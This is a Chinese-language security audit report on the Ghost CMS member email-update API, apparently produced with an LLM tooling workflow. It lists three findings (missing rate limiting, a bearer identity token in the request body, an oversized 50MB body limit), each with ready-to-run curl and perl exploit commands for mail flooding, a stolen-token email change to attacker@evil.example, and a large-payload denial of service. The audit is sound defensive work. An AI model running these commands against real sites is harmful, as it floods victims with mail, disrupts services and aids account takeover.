# 接口审计报告

## 1. 审计入口
- 审计函数：`memberController.updateEmailAddress`
- 路由/URL：`POST /members/api/member/email`
- 文件位置：
  - [ghost/core/core/server/web/members/app.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/members/app.js):58
  - [ghost/core/core/server/services/members/members-api/controllers/member-controller.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/members/members-api/controllers/member-controller.js):40
- 认证要求：请求体中的 `identity` token

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求体 | `identity` | JSON body | string | 是 | 成员 identity token |
| 请求体 | `email` | JSON body | email string | 是 | 目标新邮箱 |
| 运行时设置 | `all_blocked_email_domains` | settingsCache | array | 否 | 拒绝部分域名 |

## 3. 数据流分析

1. 路由使用 `bodyParser.json({limit:'50mb'})`。
2. 控制器检查 `identity` 是否存在，不存在则 `403`。
3. 读取目标 `email`，与 `all_blocked_email_domains` 比较。
4. 调用 `_memberRepository.getByToken(identity)` 解析旧 member，得到 `oldEmail`。
5. 调用 `_sendEmailWithMagicLink({email, tokenData, requestedType:'updateEmail'})`，向新邮箱发送确认链接。
6. 成功返回 `201 Created`。

## 4. 漏洞列表

### 漏洞 1: 缺少显式速率限制，可被滥用于向任意新邮箱发送更新确认邮件
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  接口只要持有有效 identity 即可触发向任意新邮箱发送更新邮件，没有看到与 `send-magic-link` 类似的枚举/爆破速率限制。被盗 identity 可用于邮件轰炸。
- 漏洞触发数据流：
  `identity + email` -> `_memberRepository.getByToken()` -> `_sendEmailWithMagicLink()`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/member/email HTTP/1.1
  Content-Type: application/json

  {"identity":"MEMBER_IDENTITY","email":"victim@example.com"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  seq 1 50 | xargs -I{} -P 10 curl -s 'https://target/members/api/member/email' \
    -H 'Content-Type: application/json' \
    --data '{"identity":"MEMBER_IDENTITY","email":"victim{}@example.com"}' >/dev/null
  ```
- 影响：
  可造成邮件发送滥用、队列压力和品牌信誉受损。

### 漏洞 2: `identity` 作为 body bearer 凭证，一旦泄露即可发起邮箱变更流程
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  该接口不要求当前 session，只要求 body 中的 `identity`。任何日志泄露、XSS 或前端存储泄露都可能让攻击者代表成员发起邮箱修改验证。
- 漏洞触发数据流：
  `identity` -> `_memberRepository.getByToken(identity)` -> 发新邮箱 magic link。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/member/email
  {"identity":"STOLEN_IDENTITY","email":"attacker@evil.example"}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  curl -i 'https://target/members/api/member/email' \
    -H 'Content-Type: application/json' \
    --data '{"identity":"STOLEN_IDENTITY","email":"attacker@evil.example"}'
  ```
- 影响：
  触发账户恢复/变更链路，增加账号接管前置条件。

### 漏洞 3: 50MB body 与业务不匹配，存在可认证 DoS 面
- 结论：存在
- 漏洞等级：低
- 漏洞原理：
  业务只需 `identity` 与 `email`，但 JSON body 上限为 50MB。对任意持有 identity 的攻击者来说，可用大 body 加重解析负担。
- 漏洞触发数据流：
  大 body -> `bodyParser.json({limit:'50mb'})` -> `updateEmailAddress()`。
- 漏洞触发 URL 参数构造：
  ```http
  POST /members/api/member/email
  {"identity":"MEMBER_IDENTITY","email":"a@b.c","padding":"AAAA...."}
  ```
- 漏洞利用脚本或命令行：
  ```bash
  perl -e 'print "{\"identity\":\"TOKEN\",\"email\":\"a@b.c\",\"padding\":\"" . ("A"x15000000) . "\"}"' | \
  curl -s 'https://target/members/api/member/email' \
    -H 'Content-Type: application/json' \
    --data-binary @-
  ```

## 5. 待验证点
- 需要确认 `_sendEmailWithMagicLink()` 是否会对 updateEmail 类型做额外速率限制。
- 需要确认 identity token 有效期是否足够短。

## 6. 结论
该接口最值得关注的是邮件发送滥用面和 body bearer token 模式。它不一定直接导致账户接管，但非常适合作为滥发和社工前置接口。
